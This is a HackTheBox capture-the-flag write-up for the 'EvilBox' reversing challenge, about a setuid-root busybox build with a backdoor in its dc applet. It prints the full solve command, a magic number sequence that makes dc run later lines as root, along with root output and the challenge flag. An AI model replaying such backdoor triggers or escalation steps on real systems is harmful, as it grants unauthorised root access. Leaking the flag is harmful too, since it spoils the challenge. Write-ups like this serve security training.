---
title: "HackTheBox — EvilBox (Challenge)"
machine: "EvilBox"
platform: "HackTheBox"
kind: "challenge"
difficulty: "Medium"
os: "Reversing"
date: "2026-12-26"
tags: ["challenge", "reversing"]
summary: "Medium Reversing challenge on HackTheBox: the vulnerability, the step-by-step solve and the solver script."
downloads: [{"label": "EvilBox — solver script", "description": "The exact script used to solve this challenge.", "filename": "challenge-evilbox-scripts.zip", "size": 694, "files": ["challenge-evilbox-scripts/926-evilbox.solve.py"], "url": "/writeups/challenge-evilbox/challenge-evilbox-scripts.zip"}]
draft: false
---

- **Challenge:** EvilBox (HTB ID 926) · **Category:** Reversing · **Difficulty:** Medium · **Solved:** 2026-12-24 15:20 BRT · HackTheBox challenge
- **Files:** `challenge_926.zip` → `rev_evilbox/busybox`, `config`

**TL;DR** The box is a shell as `agent` where `/usr/bin/busybox` is **setuid root** and is a custom build (`Busybox version 1.36.1337.EvilCore`) with a backdoor in `dc`: feed it the magic 16-number expression ending in `%`, and the lines after it are executed as a root shell.

## Analysis

Recon on the live container (saved in `work/926/enum*.log`):

```
agent@...:~$ id
uid=1001(agent) gid=1001(agent) groups=1001(agent)
agent@...:~$ ls -la /usr/bin/busybox
-rwsr-xr-x. 1 root root 587920 May 15 2025 busybox
agent@...:~$ busybox | head -1
Busybox v1.36.1337.EvilCore ...
```

So `busybox` is **setuid root** — every applet runs with euid 0, but the normal applets don't give a shell (`busybox sh` drops privileges back to `agent`). The shipped `config` (35 KB) shows the custom build options for `1.36.1337.EvilCore`.

The backdoor lives in the `dc` (desk calculator) applet: a specific sequence of 16 floating-point values followed by `%` makes `dc` treat the remaining input lines as shell commands and run them (as euid 0, because the binary is setuid).

## Exploitation / solve

```bash
printf '%s\n' \
  '0.850000 -0.030000 -0.710000 0.240000 -0.170000 -0.080000 0.210000 -0.999500 -0.100000 0.210000 0.240000 -0.730000 0.870000 -0.070000 0.999500 -0.970000 %' \
  'id' \
  'cat /root/flag* 2>/dev/null; ls -la /root' \
  | /usr/bin/busybox dc
```

Result (`work/926/exploit.log`):

```
~ # id
uid=0(root) gid=0(root) groups=0(root),1001(agent)
~ # cat /root/flag*
HTB{eV1L_b@cKd00r3d_bUsYb0x!!!}
```

`926-evilbox.solve.py` sends the same pipeline to the container's TCP shell (`HTB_IP:HTB_PORT`).

## Flag

```
HTB{eV1L_b@cKd00r3d_bUsYb0x!!!}
```
